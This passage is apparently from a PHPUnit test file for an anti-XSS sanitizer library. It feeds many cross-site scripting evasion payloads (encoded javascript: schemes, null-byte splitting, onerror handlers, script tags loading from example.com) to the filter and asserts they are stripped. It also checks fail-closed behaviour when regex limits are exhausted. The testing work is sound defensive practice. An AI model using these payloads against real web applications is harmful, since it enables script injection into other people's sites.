        static::assertSame('<img src="on=\'">"&lt;svg&gt; =alert&#40;1&#41; =alert&#40;1&#41;>', (new AntiXSS())->xss_clean('<img src="on=\'">"<svg> onerror=alert(1) onmouseover=alert(1)>'));
        static::assertSame('<img src="x"> on=\'x\' =``,alert&#40;1&#41;>', (new AntiXSS())->xss_clean('<img src="x"> on=\'x\' onerror=``,alert(1)>'));
        static::assertSame('<img src="x"> on=\'x\' ononerror=error=``,alert&#40;1&#41;>', (new AntiXSS())->xss_clean('<img src="x"> on=\'x\' ononerror=error=``,alert(1)>'));
        static::assertSame('<img src="0" width="0" alt="src=&quot;src=0 width=0 =alert&#40;unescape(/dang quotes!/.source&#41;)//\" />', (new AntiXSS())->xss_clean('<img src="0" width="0" alt="src=&quot;src=0 width=0 onerror=alert(unescape(/dang%20quotes!/.source))//\" />'));
        static::assertSame('<a&lt; >', (new AntiXSS())->xss_clean('<a< onmouseover="alert(1)">'));
        static::assertSame('<img src="x"> on=\'x\' =,xssm()>', (new AntiXSS())->xss_clean('<img src="x"> on=\'x\' onerror=,xssm()>'));
        static::assertSame('<image src="" >', (new AntiXSS())->xss_clean('<image src="<>" onerror=\'alert(1)\'>'));
        static::assertSame('<b "=&lt;= >', (new AntiXSS())->xss_clean('<b "=<= onmouseover=alert(1)>'));
        static::assertSame('<b a=&lt;=" >', (new AntiXSS())->xss_clean('<b a=<=" onmouseover="alert(1),1>1">'));
        static::assertSame('<b "="&lt; x=" =alert&#40;1&#41;//">', (new AntiXSS())->xss_clean('<b "="< x=" onmouseover=alert(1)//">'));
        static::assertSame('&lt;meta http-equiv="refresh" content="0;url=;"&gt;', (new AntiXSS())->xss_clean('<meta http-equiv="refresh" content="0;url=javascript:document.vulnerable=true;">'));
        static::assertSame('&lt;&gt;&lt;&lt;meta &lt;meta http-equiv="refresh" content="5; URL=https://foo.bar?hacked=1/"&gt;', (new AntiXSS())->xss_clean('<><<meta <meta http-equiv="refresh" content="5; URL=https://foo.bar?hacked=1/">'));
        static::assertSame('-->&lt;!-- --\x3E> <img > --&gt;', (new AntiXSS())->xss_clean('--><!-- --\x3E> <img src=xxx:x onerror=javascript:alert(1)> -->'));
    }

    /**
     * all tests from drupal
     */
    public function testXss()
    {
        $cases = [
            // Tag stripping, different ways to work around removal of HTML tags.
            [
                '<script>alert(0)</script>',
                '',
                'script',
                'HTML tag stripping -- simple script without special characters.',
            ],
            [
                '<script src="http://www.example.com" />',
                '',
                'script',
                'HTML tag stripping -- empty script with source.',
            ],
            [
                '<ScRipt sRc=http://www.example.com/>',
                '',
                'script',
                'HTML tag stripping evasion -- varying case.',
            ],
            [
                "<script\nsrc\n=\nhttp://www.example.com/\n>",
                '',
                'script',
                'HTML tag stripping evasion -- multiline tag.',
            ],
            [
                '<script/a src=http://www.example.com/a.js></script>',
                '',
                'script',
                'HTML tag stripping evasion -- non whitespace character after tag name.',
            ],
            [
                '<script/src=http://www.example.com/a.js></script>',
                '',
                'script',
                'HTML tag stripping evasion -- no space between tag and attribute.',
            ],
            // Null between < and tag name works at least with IE6.
            [
                "<\0scr\0ipt>alert(0)</script>",
                '',
                'ipt',
                'HTML tag stripping evasion -- breaking HTML with nulls.',
            ],
            [
                '<scrscriptipt src=http://www.example.com/a.js>',
                '<scrscriptipt src=http://www.example.com/a.js>',
                'script',
                'HTML tag stripping evasion -- filter just removing "script".',
            ],
            [
                '<<script>alert(0);//<</script>',
                '',
                'script',
                'HTML tag stripping evasion -- double opening brackets.',
            ],
            [
                '< <script >alert(0);//<</ script >',
                '',
                'script',
                'HTML tag stripping evasion -- double opening brackets.',
            ],
            [
                '< <script< >alert(0);//<</ script >',
                '',
                'script',
                'HTML tag stripping evasion -- double opening brackets.',
            ],
            [
                '< $2.20< <script< >alert(0);//<</ script >',
                '< $2.20< ',
                'script',
                'HTML tag stripping evasion -- double opening brackets + x.',
            ],
            [
                '<script src=http://www.example.com/a.js?<b>',
                '',
                'script',
                'HTML tag stripping evasion -- no closing tag.',
            ],
            // DRUPAL-SA-2008-047: This doesn't seem exploitable, but the filter should
            // work consistently.
            [
                '<script>>',
                '',
                'script',
                'HTML tag stripping evasion -- double closing tag.',
            ],
            [
                '<script src=//www.example.com/.a>',
                '',
                'script',
                'HTML tag stripping evasion -- no scheme or ending slash.',
            ],
            [
                '<script src=http://www.example.com/.a',
                '',
                'script',
                'HTML tag stripping evasion -- no closing bracket.',
            ],
            [
                '<script src=http://www.example.com/ <',
                '',
                'script',
                'HTML tag stripping evasion -- opening instead of closing bracket.',
            ],
            [
                '<nosuchtag attribute="newScriptInjectionVector">',
                '<nosuchtag attribute="newScriptInjectionVector">',
                'nosuchtag',
                'HTML tag stripping evasion -- unknown tag.',
            ],
            [
                '<t:set attributeName="innerHTML" to="&lt;script defer&gt;alert(0)&lt;/script&gt;">',
                '<t:set attributeName="innerHTML" to="alert&#40;0&#41;">',
                't:set',
                'HTML tag stripping evasion -- colon in the tag name (namespaces\' tricks).',
            ],
            [
                '<img """><script>alert(0)</script>',
                '<img """>',
                'script',
                'HTML tag stripping evasion -- a malformed image tag.',
                ['img'],
            ],
            [
                '<blockquote><script>alert(0)</script></blockquote>',
                '<blockquote></blockquote>',
                'script',
                'HTML tag stripping evasion -- script in a blockqoute.',
                ['blockquote'],
            ],
            [
                '<!--[if true]><script>alert(0)</script><![endif]-->',
                '&lt;!--[if true]>&lt;![endif]--&gt;',
                'script',
                'HTML tag stripping evasion -- script within a comment.',
            ],
            // Dangerous attributes removal.
            [
                '<p onmouseover="http://www.example.com/">',
                '<p >',
                'onmouseover',
                'HTML filter attributes removal -- events, no evasion.',
                ['p'],
            ],
            [
                '<li style="list-style-image: url(javascript:alert(0))">',
                '<li >',
                'style',
                'HTML filter attributes removal -- style, no evasion.',
                ['li'],
            ],
            [
                '<img onerror   =alert(0)>',
                '<img >',
                'onerror',
                'HTML filter attributes removal evasion -- spaces before equals sign.',
                ['img'],
            ],
            [
                '<img onabort!#$%&()*~+-_.,:;?@[/|\]^`=alert(0)>',
                '<img >',
                'onabort',
                'HTML filter attributes removal evasion -- non alphanumeric characters before equals sign.',
                ['img'],
            ],
            [
                '<img oNmediAError=alert(0)>',
                '<img >',
                'onmediaerror',
                'HTML filter attributes removal evasion -- varying case.',
                ['img'],
            ],
            // Works at least with IE6.
            [
                "<img o\0nfocus\0=alert(0)>",
                '<img >',
                'focus',
                'HTML filter attributes removal evasion -- breaking with nulls.',
                ['img'],
            ],
            // Only whitelisted scheme names allowed in attributes.
            [
                '<img src="javascript:alert(0)">',
                '<img src="">',
                'javascript',
                'HTML scheme clearing -- no evasion.',
                ['img'],
            ],
            [
                '<img src=javascript:alert(0)>',
                '<img >',
                'javascript',
                'HTML scheme clearing evasion -- no quotes.',
                ['img'],
            ],
            // A bit like CVE-2006-0070.
            [
                '<img src="javascript:confirm(0)">',
                '<img src="">',
                'javascript',
                'HTML scheme clearing evasion -- no alert ;)',
                ['img'],
            ],
            [
                '<img src=`javascript:alert(0)`>',
                '<img >',
                'javascript',
                'HTML scheme clearing evasion -- grave accents.',
                ['img'],
            ],
            [
                '<img dynsrc="javascript:alert(0)">',
                '<img dynsrc="(0)">',
                'javascript',
                'HTML scheme clearing -- rare attribute.',
                ['img'],
            ],
            [
                '<table background="javascript:alert(0)">',
                '<table background="(0)">',
                'javascript',
                'HTML scheme clearing -- another tag.',
                ['table'],
            ],
            [
                '<base href="javascript:alert(0);//">',
                '&lt;base href=""&gt;',
                'javascript',
                'HTML scheme clearing -- one more attribute and tag.',
                ['base'],
            ],
            [
                '<img src="jaVaSCriPt:alert(0)">',
                '<img src="">',
                'javascript',
                'HTML scheme clearing evasion -- varying case.',
                ['img'],
            ],
            [
                '<img src=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#48;&#41;>',
                '<img >',
                'javascript',
                'HTML scheme clearing evasion -- UTF-8 decimal encoding.',
                ['img'],
            ],
            [
                '<img src=&#00000106&#0000097&#00000118&#0000097&#00000115&#0000099&#00000114&#00000105&#00000112&#00000116&#0000058&#0000097&#00000108&#00000101&#00000114&#00000116&#0000040&#0000048&#0000041>',
                '<img >',
                'javascript',
                'HTML scheme clearing evasion -- long UTF-8 encoding.',
                ['img'],
            ],
            [
                '<img src=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x30&#x29>',
                '<img >',
                'javascript',
                'HTML scheme clearing evasion -- UTF-8 hex encoding.',
                ['img'],
            ],
            [
                "<img src=\"jav\tascript:alert(0)\">",
                '<img src="">',
                'script',
                'HTML scheme clearing evasion -- an embedded tab.',
                ['img'],
            ],
            [
                '<img src="jav&#x09;ascript:alert(0)">',
                '<img src="">',
                'script',
                'HTML scheme clearing evasion -- an encoded, embedded tab.',
                ['img'],
            ],
            [
                '<img src="jav&#x000000A;ascript:alert(0)">',
                '<img src="">',
                'script',
                'HTML scheme clearing evasion -- an encoded, embedded newline.',
                ['img'],
            ],
            [
                "<img src=\"\n\n\nj\na\nva\ns\ncript:alert(0)\">",
                '<img src="">',
                'cript',
                'HTML scheme clearing evasion -- broken into many lines.',
                ['img'],
            ],
            [
                "<img src=\"jav\0a\0\0cript:alert(0)\">",
                '<img src="">',
                'cript',
                'HTML scheme clearing evasion -- embedded nulls.',
                ['img'],
            ],
            [
                '<img src="vbscript:msgbox(0)">',
                '<img src="">',
                'vbscript',
                'HTML scheme clearing evasion -- another scheme.',
                ['img'],
            ],
            [
                '<img src="nosuchscheme:notice(0)">',
                '<img src="nosuchscheme:notice(0)">',
                'nosuchscheme',
                'HTML scheme clearing evasion -- unknown scheme.',
                ['img'],
            ],
            // DRUPAL-SA-2008-006: Invalid UTF-8, these only work as reflected XSS with
            // Internet Explorer 6.
            [
                "<p arg=\"\xe0\">\" style=\"background-image: url(j\xe0avas\xc2\xa0cript:alert(0));\"\xe0<p>",
                '<p arg="">" style="background-image: url((0));"<p>',
                'style',
                'HTML filter -- invalid UTF-8.',
                ['p'],
            ],
            [
                '<img src=" &#14;  javascript:alert(0)">',
                '<img src="">',
                'javascript',
                'HTML scheme clearing evasion -- spaces and metacharacters before scheme.',
                ['img'],
            ],
        ];

        foreach ($cases as $caseArray) {
            static::assertSame($caseArray[1], (new AntiXSS())->xss_clean($caseArray[0]), 'error by: ' . $caseArray[0]);
        }
    }

    public function testEscapedHtmlInsidePreTags()
    {
        $content = '
            <pre><code>
                $foo  = "&lt;p class=\"foo\"&gt;bar&lt;/p&gt;";
            </code></pre>
        ';

        static::assertSame($content, (new AntiXSS())->xss_clean($content));

        // --

        $content = '
            <pre><code>
                &lt;script&gt;
                    foo();
                &lt;/script&gt;
            </code></pre>
        ';

        $expected = '
            <pre><code>
                
                    foo();
                
            </code></pre>
        ';

        static::assertSame($expected, (new AntiXSS())->xss_clean($content));
    }

    public function testJavascriptLikeTextInsidePreAndCodeTagsIsSanitizedByDefault()
    {
        $content = "<pre>\n.innerHTML\n.appendChild\neval(1)\n.onclick\n</pre>";
        $expected = "<pre>\n\n\neval&#40;1&#41;\n.onclick\n</pre>";

        static::assertSame($expected, (new AntiXSS())->xss_clean($content));
    }

    public function testJavascriptLikeTextInsidePreAndCodeTagsCanBePreserved()
    {
        $content = "<pre>\n.innerHTML\n.appendChild\neval(1)\n.onclick\n</pre>";
        $antiXss = new AntiXSS();
        $antiXss->setKeepPreAndCodeTagContent(true);

        static::assertSame($content, $antiXss->xss_clean($content));
    }

    public function testEscapedHtmlInsidePreTagsCanBePreserved()
    {
        $content = '
            <pre><code>
                &lt;script&gt;
                    foo();
                &lt;/script&gt;
            </code></pre>
        ';
        $antiXss = new AntiXSS();
        $antiXss->setKeepPreAndCodeTagContent(true);

        static::assertSame($content, $antiXss->xss_clean($content));
    }

    public function testKeepPreAndCodeTagContentStillSanitizesStringsWithoutPreOrCodeTags()
    {
        $antiXss = new AntiXSS();
        $antiXss->setKeepPreAndCodeTagContent(true);

        static::assertSame('before eval&#40;1&#41; after', $antiXss->xss_clean('before eval(1) after'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testMalformedPreTagStillFallsBackToNormalSanitizing()
    {
        $antiXss = new AntiXSS();
        $antiXss->setKeepPreAndCodeTagContent(true);

        static::assertSame('&lt;pre foo="bar"', $antiXss->xss_clean('<pre foo="bar"'));
        static::assertTrue($antiXss->isXssFound());
    }

    /**
     * @return array<string, array{string}>
     */
    public static function provideHarmlessPreAndCodeTagContent(): array
    {
        return [
            'highlighted code'      => ['<pre><code class="language-js"><span class="hljs-keyword">return</span> <b>eval</b>(document.cookie) + alert(1);</code></pre>'],
            'attributes'            => ['<pre class="a" data-line=\'1,2\' tabindex=0 hidden><a name="l1"href="#l1" title="a > b">1</a> eval(1)<br/><img src="x.png" alt="" /></pre>'],
            'nested'                => ['<code>eval(1) <pre>eval(2)</pre> <code>eval(3)</code></code>'],
            'not nested correctly'  => ['<pre>eval(1) <code>eval(2) </pre> foo </code>'],
            'upper case'            => ['<PRE CLASS="a">eval(1)</PRE >'],
            'lines'                 => ["<pre\n\tclass = \"a\"\n>\neval(1)\r\n</pre\n>"],
            'text with "<" and ">"' => ['<pre>if (1 < 2 && 5 > 4) { eval(1); }</pre>'],
            'encoded html'          => ['<pre>&lt;a href="javascript:alert(1)" onclick=\'eval(1)\'&gt;</pre>'],
            'multibyte'             => ['<pre title="ä">ö eval(1) 中</pre>'],
            'after other html'      => ['<h1 class="a">a < b</h1><p title="pre>">foo<br></p><hr/> <code>eval(1)</code>'],
            'after an open pre'     => ['<pre>foo <code>eval(1)</code> bar'],
        ];
    }

    /**
     * @dataProvider provideHarmlessPreAndCodeTagContent
     *
     * @param string $content
     */
    #[\PHPUnit\Framework\Attributes\DataProvider('provideHarmlessPreAndCodeTagContent')]
    public function testHarmlessPreAndCodeTagContentCanBePreserved(string $content)
    {
        $antiXss = (new AntiXSS())->setKeepPreAndCodeTagContent(true);

        static::assertSame($content, $antiXss->xss_clean($content));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testOnlyHarmlessPreAndCodeTagContentIsPreserved()
    {
        $antiXss = (new AntiXSS())->setKeepPreAndCodeTagContent(true);

        // the rest of the string is sanitized
        static::assertSame(
            'eval&#40;1&#41; <pre>eval(2)</pre> eval&#40;3&#41; <code>eval(4)</code> eval&#40;5&#41;',
            $antiXss->xss_clean('eval(1) <pre>eval(2)</pre> eval(3) <code>eval(4)</code> eval(5)')
        );
        static::assertSame(
            '&lt;!DOCTYPE html>&lt;!-- foo --&gt;<pre>a.innerHTML = eval(1)</pre>',
            $antiXss->xss_clean('<!DOCTYPE html><!-- foo --><pre>a.innerHTML = eval(1)</pre>')
        );

        // a block with XSS does not change the blocks behind it
        static::assertSame(
            '<pre>&lt;style&gt;a{b:alert&#40;1&#41;)}&lt;/style&gt;</pre> <pre>eval(2)</pre>',
            $antiXss->xss_clean('<pre><style>a{b:expression(alert(1))}</style></pre> <pre>eval(2)</pre>')
        );
    }

    /**
     * @return array<string, array{string, string}>
     */
    public static function provideXssInPreAndCodeTags(): array
    {
        return [
            'link'                       => ['<pre>eval(1) <area href=javascript:alert(1)></pre>', '<pre>eval(1) <area href=(1)></pre>'],
            'link in "code"'             => ['<code>eval(1) <area href=javascript:alert(1)></code>', '<code>eval(1) <area href=(1)></code>'],
            'link, upper case'           => ['<PRE>eval(1) <AREA HREF=JAVASCRIPT:alert(1)></PRE>', '<PRE>eval(1) <AREA HREF=(1)></PRE>'],
            'link, encoded'              => ['<pre>eval(1) <area href=j&#97;vascript&colon;alert(1)></pre>', '<pre>eval(1) <area href=(1)></pre>'],
            'link, last tag'             => ['<pre class="a">eval(1) <b title="b">c</b> <area class="d" href=javascript:alert(1)></pre>', '<pre class="a">eval(1) <b title="b">c</b> <area class="d" href=(1)></pre>'],
            'link, quote in the value'   => ['<pre>eval(1) <area title="x>" href=javascript:alert(1)></pre>', '<pre>eval(1) <area title="x>" href=(1)></pre>'],
            'link, broken quotes'        => ['<pre>eval(1) <area x"title=" href=javascript:alert(1) z=" ></pre>', '<pre>eval&#40;1&#41; <area x"title=" href=(1) z=" ></pre>'],
            'attribute of the start tag' => ['<pre href=javascript:alert(1)>eval(1)</pre>', '<pre href=(1)>eval(1)</pre>'],
            'after a comment'            => ['<!-- <pre> --> <area href=javascript:alert(1)> <!-- </pre> -->', '&lt;!-- <pre> --&gt; <area href=(1)> &lt;!-- </pre> --&gt;'],

            // no blocks: the browser reads the tags as part of an attribute
            'in an attribute'            => ['<area title="<pre>" href=javascript:alert(1) x="</pre>">', '<area title="&lt;pre>" href=(1) x="</pre>">'],
            'in an attribute, quotes'    => ['<b x"y="<pre>" title=\'eval(1)\' z="</pre>">', '<b x"y="&lt;pre>" title=\'eval&#40;1&#41;\' z="</pre>">'],
            'in an attribute, comment'   => ['<!-- > <a x="--><area title=\'"><pre>\' href=javascript:alert(1) x=\'</pre>\'>', '&lt;!-- > <a x="--&gt;&lt;area title=\'"><pre>\' href=(1) x=\'</pre>\'>'],
            'in an attribute, title'     => ['<title><a x="</title><area title=\'"><pre>\' href=javascript:alert(1) x=\'</pre>\'>', '&lt;title&gt;<a x="&lt;/title&gt;&lt;area title=\'"><pre>\' href=(1) x=\'</pre>\'>'],
            'in an attribute, "<?"'      => ['<? <a x="?><area title=\'"><pre>\' href=javascript:alert(1) x=\'</pre>\'>', '&lt;? <a x="?&gt;&lt;area title=\'"><pre>\' href=(1) x=\'</pre>\'>'],
            'not closed'                 => ['<pre>eval(1) <b title="</pre>">x</b>', '<pre>eval&#40;1&#41; <b title="&lt;/pre>">x</b>'],
        ];
    }

    /**
     * @dataProvider provideXssInPreAndCodeTags
     *
     * @param string $content
     * @param string $expected
     */
    #[\PHPUnit\Framework\Attributes\DataProvider('provideXssInPreAndCodeTags')]
    public function testXssInPreAndCodeTagsIsNotPreserved(string $content, string $expected)
    {
        $antiXss = (new AntiXSS())->setKeepPreAndCodeTagContent(true);

        static::assertSame($expected, $antiXss->xss_clean($content));
        static::assertTrue($antiXss->isXssFound());

        // another block in front of it is still preserved
        static::assertSame('<pre>eval(2)</pre>' . $expected, $antiXss->xss_clean('<pre>eval(2)</pre>' . $content));
    }

    public function testStyleContentInPreAndCodeTagsIsNotPreserved()
    {
        $antiXss = (new AntiXSS())->setKeepPreAndCodeTagContent(true)->removeEvilHtmlTags(['style']);

        static::assertSame(
            '<pre>eval(1) <style class="a">a{color:red}</style></pre>',
            $antiXss->xss_clean('<pre>eval(1) <style class="a">a{color:red}</style></pre>')
        );
        static::assertSame(
            (new AntiXSS())->removeEvilHtmlTags(['style'])->xss_clean('<pre><style>a{b:expression(alert(1))}</style></pre>'),
            $antiXss->xss_clean('<pre><style>a{b:expression(alert(1))}</style></pre>')
        );
        static::assertTrue($antiXss->isXssFound());
    }

    public function testNestedCleanOfAttributeValuesIsNotRepeatedOnEveryPass()
    {
        // only one escape step of "%25u0025...u0041" is decoded per pass, and every pass cleaned the (unchanged)
        // "title" value again, on every nesting level: ~26 seconds for these 1264 bytes
        $slowTag = static function ($lt, $gt) {
            return $lt . 'b %25' . \str_repeat('u0025', 78) . 'u0041' . $gt;
        };
        $innermost = $slowTag('%25u003C', '%25u003E');
        $inner = "%u003Cb title='" . $innermost . "'%u003E" . $slowTag('%u003C', '%u003E');
        $str = '<b title="' . $inner . '">' . $slowTag('<', '>');

        $antiXss = new AntiXSS();
        $start = \microtime(true);
        $result = $antiXss->xss_clean($str);
        static::assertLessThan(5.0, \microtime(true) - $start);
        // INFO: the string needs more passes than "MAX_MAIN_LOOP_PASSES", so only plain text is kept (fail closed)
        static::assertSame(\strlen($result), \strcspn($result, '<>"\'&=:'));
        static::assertTrue($antiXss->isXssFound());

        // the clones use the cache of the "xss_clean()"-call, too: at most one result per nesting level and pass
        // (the values change while the main loop still decodes them)
        //
        // INFO: "xss_clean()" releases the cache at its end, so the passes of its main loop are run here
        $antiXss = new AntiXSS();
        $strPass = $str;
        $passes = 0;
        do {
            $strBefore = $strPass;
            $strPass = $this->invokeMethod($antiXss, '_do', [$strPass]);
        } while ($strBefore !== $strPass && ++$passes <= 12);
        $cacheCount = \count($this->invokeProperty($antiXss, '_cache_nested_clean'));
        static::assertGreaterThan(0, $cacheCount);
        static::assertLessThanOrEqual(2 * 11, $cacheCount);
    }

    public function testNestedCleanResultsDependOnTheSettingsAndTheNestingDepth()
    {
        // INFO: "%u003Cfoo%u003E" is only decoded (and checked) in the nested call for the attribute value
        $antiXss = new AntiXSS();
        foreach (['<b title="%u003Cfoo%u003E">x</b>', '<a href="%u003Cfoo%u003E">x</a>'] as $str) {
            static::assertSame($str, $antiXss->xss_clean($str));
            static::assertFalse($antiXss->isXssFound());
        }

        // the settings can be changed between two calls
        $antiXss->addEvilHtmlTags(['foo']);
        static::assertSame('<b title="&lt;foo&gt;">x</b>', $antiXss->xss_clean('<b title="%u003Cfoo%u003E">x</b>'));
        static::assertTrue($antiXss->isXssFound());
        static::assertSame('<a href="">x</a>', $antiXss->xss_clean('<a href="%u003Cfoo%u003E">x</a>'));
        static::assertTrue($antiXss->isXssFound());

        // the same value is kept as "title", but it is nested too deeply (fail closed) as "title" inside of "alt"
        $value = '%u003Ca href=%u0022x y%u0022%u003E';
        $nested = "%u003Cb title='" . \str_replace('%u', '%25u', $value) . "'%u003E";
        $antiXss = new AntiXSS();
        static::assertSame(
            '<b title="' . $value . '" alt="&lt;b title=\'&lt;a href=&quot;&quot;&gt;\'&gt;">',
            $antiXss->xss_clean('<b title="' . $value . '" alt="' . $nested . '">')
        );
        static::assertTrue($antiXss->isXssFound());
    }

    public function testNestedCleanCacheIsLimited()
    {
        $antiXss = new AntiXSS();
        $max = (new \ReflectionClassConstant(AntiXSS::class, 'MAX_NESTED_CLEAN_CACHE_SIZE'))->getValue();

        for ($i = 0; $i < $max + 10; ++$i) {
            $this->invokeMethod($antiXss, '_nested_clean', [(string) $i]);
        }
        static::assertCount($max, $this->invokeProperty($antiXss, '_cache_nested_clean'));

        // a value that does not fit into the cache anymore is cleaned like before
        static::assertFalse($this->invokeMethod($antiXss, '_nested_clean', ['foo']));
        static::assertSame('eval&#40;1&#41;', $this->invokeMethod($antiXss, '_nested_clean', ['eval(1)']));
        static::assertCount($max, $this->invokeProperty($antiXss, '_cache_nested_clean'));
    }

    /**
     * Under an artificially tiny "pcre.backtrack_limit", "preg_replace()" /
     * "preg_replace_callback()" can return null instead of a sanitized result
     * (this simulates what a deliberate ReDoS-style payload could also trigger
     * against the real default limit). The exact byte-for-byte fallback output
     * depends on the PCRE build (PCRE1 vs. PCRE2, JIT on/off, ...), so this
     * asserts the security property that actually matters -- the dangerous
     * "javascript:" scheme must never survive in the output -- rather than one
     * specific skeleton string, which would make the test itself PCRE-version
     * fragile. See the "fail closed, never fail open" fallbacks in
     * "_failClosedRemoveTag()".
     */
    public function testJavascriptRemovalFallsBackUnderTightBacktrackLimit()
    {
        $originalBacktrackLimit = \ini_get('pcre.backtrack_limit');

        try {
            \ini_set('pcre.backtrack_limit', '6');

            $testCases = [
                '<a href="javascript:alert(1)" title="x">x</a>',
                '<img src="javascript:alert(1)">',
                '<audio src="javascript:alert(1)"></audio>',
                '<video src="javascript:alert(1)"></video>',
            ];

            foreach ($testCases as $before) {
                $after = (new AntiXSS())->xss_clean($before);

                static::assertFalse(\stripos($after, 'javascript:') !== false, $before);
                static::assertFalse(\stripos($after, '<script') !== false, $before);
            }
        } finally {
            if ($originalBacktrackLimit !== false) {
                \ini_set('pcre.backtrack_limit', (string) $originalBacktrackLimit);
            }
        }
    }

    /**
     * "_decode_entity()" collects the quoted attributes of a tag in a loop. A value that is longer than the
     * "pcre.backtrack_limit" lets that "preg_match()" fail, and this must not be taken for "no more attributes":
     * before, the attributes behind such a value were never decoded, so that an entity-encoded "javascript:" was
     * returned unchanged and was not reported as XSS (with the stock limit of 1000000: a value of about 1 MB).
     *
     * INFO: a moderate limit keeps the input small, the first length is the control below the limit
     */
    public function testAttributesBehindValueLongerThanBacktrackLimitAreDecoded()
    {
        $backtrackLimit = 10000;
        $originalBacktrackLimit = \ini_get('pcre.backtrack_limit');

        foreach (['"', '\''] as $quote) {
            foreach ([$backtrackLimit - 100, $backtrackLimit + 100] as $length) {
                $before = \str_replace(
                    '"',
                    $quote,
                    '<area shape="default" title="' . \str_repeat('x', $length) . '" href="&#106;avascript:alert`1`">'
                );
                $message = 'quote: ' . $quote . ', length: ' . $length;

                try {
                    \ini_set('pcre.backtrack_limit', (string) $backtrackLimit);

                    $antiXss = new AntiXSS();
                    $after = $antiXss->xss_clean($before);
                } finally {
                    if ($originalBacktrackLimit !== false) {
                        \ini_set('pcre.backtrack_limit', (string) $originalBacktrackLimit);
                    }
                }

                static::assertTrue($antiXss->isXssFound(), $message);
                static::assertNotSame($before, $after, $message);
                // INFO: decoded like in the browser, so this does not depend on which step removed it
                static::assertFalse(
                    \stripos(\html_entity_decode($after, \ENT_QUOTES | \ENT_HTML5, 'UTF-8'), 'javascript:') !== false,
                    $message
                );
            }
        }
    }

    /**
     * Direct unit coverage of the "fail closed, never fail open" helpers used when
     * the regex-based removal in "_remove_disallowed_javascript()" /
     * "_remove_evil_attributes()" cannot run at all (e.g. "pcre.backtrack_limit"
     * exhausted). They must never return the untouched, still-dangerous input.
     */
    public function testFailClosedTagRemovalNeverLeavesRawPayload()
    {
        $antiXss = new AntiXSS();

        static::assertSame(
            'x</a>',
            $this->invokeMethod($antiXss, '_failClosedRemoveTag', ['<a href="javascript:alert(1)" title="x">x</a>', 'a'])
        );
        static::assertSame(
            '',
            $this->invokeMethod($antiXss, '_failClosedRemoveTag', ['<img src="javascript:alert(1)">', 'img'])
        );
        static::assertSame(
            'prefix alert(1)</script> suffix',
            $this->invokeMethod($antiXss, '_failClosedRemoveTag', ['prefix <script>alert(1)</script> suffix', 'script'])
        );

        // must not false-positive on an unrelated tag that merely starts with the same name
        static::assertSame(
            '<audioplayer src="ok">keep</audioplayer>',
            $this->invokeMethod($antiXss, '_failClosedRemoveTag', ['<audioplayer src="ok">keep</audioplayer>', 'audio'])
        );

        // must not hang/crash on an unterminated tag
        static::assertSame(
            'no closing bracket',
            $this->invokeMethod($antiXss, '_failClosedRemoveTag', ['<a href="ok">no closing bracket', 'a'])
        );
    }

    public function testFailClosedAttributeRemovalNeverLeavesRawPayload()
    {
        $antiXss = new AntiXSS();
        $names = ['onclick', 'onload', 'style'];

        static::assertSame(
            '<div >x</div>',
            $this->invokeMethod($antiXss, '_failClosedRemoveAttributesByName', ['<div onclick="alert(1)">x</div>', $names])
        );
        static::assertSame(
            '<div >x</div>',
            $this->invokeMethod($antiXss, '_failClosedRemoveAttributesByName', ["<div onclick='alert(1)'>x</div>", $names])
        );
        static::assertSame(
            '<div >x</div>',
            $this->invokeMethod($antiXss, '_failClosedRemoveAttributesByName', ['<div style="background:url(javascript:alert(1))">x</div>', $names])
        );

        // malformed/unquoted value: the attribute name itself must still be neutralized
        static::assertFalse(
            \stripos($this->invokeMethod($antiXss, '_failClosedRemoveAttributesByName', ['<div onclick=alert(1)>x</div>', $names]), 'onclick') !== false
        );
    }

    /**
     * The UTF-8 clean-up at the start of "xss_clean()" must fail closed, if PCRE fails in the vendor method:
     * without "ext-mbstring", "UTF8::replace_diamond_question_mark()" uses "UTF8::clean()", which casts a failed
     * "preg_replace()" to "", so that the string was erased before the backup in "_do()" and "xss_clean()"
     * returned the original, unchecked input (with "isXssFound() === false").
     *
     * INFO: in a separate process, because the support info of "UTF8" is changed here and so that the vendor
     *       pattern is compiled with the given "pcre.jit" setting
     *
     * @dataProvider provideJitSettingsForUtf8CleanUp
     *
     * @runInSeparateProcess
     *
     * @preserveGlobalState disabled
     *
     * @param string $jit
     *
     * @return void
     */
    #[DataProvider('provideJitSettingsForUtf8CleanUp')]
    #[\PHPUnit\Framework\Attributes\RunInSeparateProcess]
    #[\PHPUnit\Framework\Attributes\PreserveGlobalState(false)]
    public function testUtf8CleanUpFailsClosedIfPcreFails($jit)
    {
        // the vendor method uses PCRE only without "ext-mbstring", so that path is forced here
        UTF8::checkForSupport();
        $property = new \ReflectionProperty(UTF8::class, 'SUPPORT');
        if (\PHP_VERSION_ID < 80100) {
            $property->setAccessible(true);
        }
        $property->setValue(null, ['mbstring' => false] + $property->getValue());

        // INFO: 100 multi-byte chars in a row, so that one match of the vendor pattern needs more than 100 steps,
        //       with and without the JIT
        $script = '<script>alert(1)</script>';
        $payload = \str_repeat('€', 100) . $script;

        $originalJit = \ini_get('pcre.jit');
        $originalBacktrackLimit = \ini_get('pcre.backtrack_limit');
        \ini_set('pcre.jit', $jit);
        \ini_set('pcre.backtrack_limit', '100');
        try {
            $antiXss = new AntiXSS();
            $result = $antiXss->xss_clean($payload);
            $xssFound = $antiXss->isXssFound();
        } finally {
            \ini_set('pcre.jit', (string) $originalJit);
            \ini_set('pcre.backtrack_limit', (string) $originalBacktrackLimit);
        }

        static::assertFalse(\stripos($result, '<script'), $result);
        static::assertTrue($xssFound);

        // with the default limit, the padding is kept and only the script is removed
        $antiXss = new AntiXSS();
        static::assertSame(\str_repeat('€', 100), $antiXss->xss_clean($payload));
        static::assertTrue($antiXss->isXssFound());
    }

    /**
     * @return array<string, array{0: string}>
     */
    public static function provideJitSettingsForUtf8CleanUp(): array
    {
        return [
            'pcre.jit=0' => ['0'],
            'pcre.jit=1' => ['1'],
        ];
    }

    public function testJsRemovalCallbackHandlesEmptyMatchDefensively()
    {
        $antiXss = new AntiXSS();
        $method = new \ReflectionMethod($antiXss, '_js_removal_callback');
        if (\PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }

